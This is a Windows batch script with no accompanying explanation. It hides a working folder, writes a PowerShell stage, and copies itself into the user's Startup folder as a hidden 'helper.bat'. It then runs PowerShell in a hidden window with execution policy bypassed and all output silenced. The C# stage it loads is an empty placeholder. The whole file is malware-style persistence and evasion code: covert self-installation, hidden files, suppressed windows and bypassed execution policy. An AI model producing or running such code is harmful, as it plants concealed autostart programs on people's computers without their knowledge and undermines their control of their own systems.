@echo off
set "TD=%USERPROFILE%\AppData\temp_work"
mkdir "%TD%" >nul 2>&1
attrib +h "%TD%" >nul 2>&1
set "BAT_SELF=%~f0"
set "CS=%TD%\stage.cs"
>"%CS%" echo public class S { public static void Go() {} }
set "PS=%TD%\stage.ps1"
>"%PS%" echo $self = $env:BAT_SELF
>>"%PS%" echo $startup = Join-Path $env:APPDATA 'Microsoft\Windows\Start Menu\Programs\Startup'
>>"%PS%" echo $sd = Join-Path $startup 'helper.bat'
>>"%PS%" echo Copy-Item -Path $self -Destination $sd -Force
>>"%PS%" echo $item = Get-Item $sd; $item.Attributes = $item.Attributes -bor [IO.FileAttributes]::Hidden
>>"%PS%" echo Add-Type -Path "%CS%"
powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "%PS%" >nul 2>&1
